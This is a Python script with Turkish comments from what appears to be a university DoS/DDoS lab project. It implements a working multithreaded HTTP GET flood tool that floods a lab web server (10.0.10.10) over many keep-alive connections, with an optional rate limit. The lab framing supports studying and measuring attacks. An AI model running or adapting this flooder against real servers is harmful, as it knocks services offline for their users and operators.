#!/usr/bin/env python3
"""DoS/DDoS projesi - HTTP flood yükü (Kişi 1)

Bir saldırgan cihazın içinde çalışır: web sunucusuna çok sayıda bağlantıyı aynı
anda açıp durmadan sayfa isteği gönderir. hping3 gibi tek paket değil, gerçek
HTTP isteğidir; web sunucusunu ve paylaşılan dar bağlantıyı meşgul eder, böylece
normal kullanıcının sayfası yavaşlar. Bir ziyaretten farkı: tek kullanıcı birkaç
istek atıp bekler, flood ise onlarca bağlantıyı hiç durmadan sürer.

Tek başına denemek için (saldırgan cihazda):
  python3 http_yuku.py 10.0.10.10 --sure 10 --baglanti 50
  python3 http_yuku.py 10.0.10.10 --sure 10 --baglanti 50 --hiz 100   saniyede en çok 100 istek

Asıl kullanım http_deney.py içindendir; o, 1 veya 4 saldırgandan toplam eşzamanlı
bağlantıyı eşit bölerek çağırır. demo.py de http_yuku slotundan bunu çağırabilir.
"""
import argparse
import random
import socket
import sys
import threading
import time

ALAN = "proje.test"


def _bogucu(hedef_ip, yol, istek, bitis, sayac, dur, aralik=0):
    """Tek bir bağlantı hattı: bitene kadar ardı ardına istek gönderir.

    aralik > 0 ise iki istek arasında en az bu kadar saniye bekler. Yanıt geciktiyse
    kaçan istekler sonradan toplu gönderilmez; yoksa istenen hız aşılırdı.
    """
    n = 0
    sira = time.time() + random.uniform(0, aralik)   # hatlar aynı anda göndermesin
    dur_bu = False                    # sıradaki istek süre bitiminden sonraya kaldı
    while time.time() < bitis and not dur.is_set() and not dur_bu:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect((hedef_ip, 80))
            while time.time() < bitis and not dur.is_set():
                if aralik:
                    bekle = sira - time.time()
                    if sira >= bitis:
                        dur_bu = True
                        break
                    if bekle > 0:
                        time.sleep(bekle)
                    sira = max(sira, time.time()) + aralik
                s.sendall(istek)
                n += 1
                veri = s.recv(4096)          # sunucuyu cevaplamaya zorla
                if not veri:
                    break
        except OSError:
            pass                              # reddedilen/zaman aşan bağlantı: saldırının kendisi
        finally:
            try:
                s.close()
            except OSError:
                pass
    sayac.append(n)


def flood(hedef_ip, saniye, baglanti=50, yol="/", sunucu_adi="web", hiz=None):
    """saniye boyunca 'baglanti' kadar eşzamanlı hattan HTTP GET yağdırır.

    Keep-alive kullanır: her hat bağlantıyı açık tutup üst üste ister; böylece
    az sayıda cihazdan yüksek istek hızına çıkılır. hiz verilirse saniyede en çok
    o kadar istek gönderir (hatlara eşit bölünür), verilmezse sınırsızdır.
    Gönderilen istek sayısını döndürür.
    """
    istek = (f"GET {yol} HTTP/1.1\r\nHost: {sunucu_adi}.{ALAN}\r\n"
             f"User-Agent: flood\r\n\r\n").encode()
    bitis = time.time() + saniye
    dur = threading.Event()
    sayac = []                         # her hat kendi istek sayısını ekler
    isler = [threading.Thread(target=_bogucu, args=(hedef_ip, yol, istek, bitis, sayac, dur,
                                                    baglanti / hiz if hiz else 0))
             for _ in range(baglanti)]
    for i in isler:
        i.start()
    try:
        for i in isler:
            i.join()
    except KeyboardInterrupt:
        dur.set()
    return sum(sayac)


def main():
    p = argparse.ArgumentParser(description="HTTP flood yükü (tek saldırgan)")
    p.add_argument("hedef", help="web sunucusunun IP'si, örn. 10.0.10.10")
    p.add_argument("--sure", type=float, default=10, help="saniye")
    p.add_argument("--baglanti", type=int, default=50, help="eşzamanlı bağlantı sayısı")
    p.add_argument("--hiz", type=float, help="saniyede en çok istek (verilmezse sınırsız)")
    a = p.parse_args()
    if a.hiz is not None and a.hiz <= 0:
        p.error("--hiz pozitif olmalı")
    n = flood(a.hedef, a.sure, a.baglanti, hiz=a.hiz)
    print(f"{n} istek gönderildi")


if __name__ == "__main__":
    main()
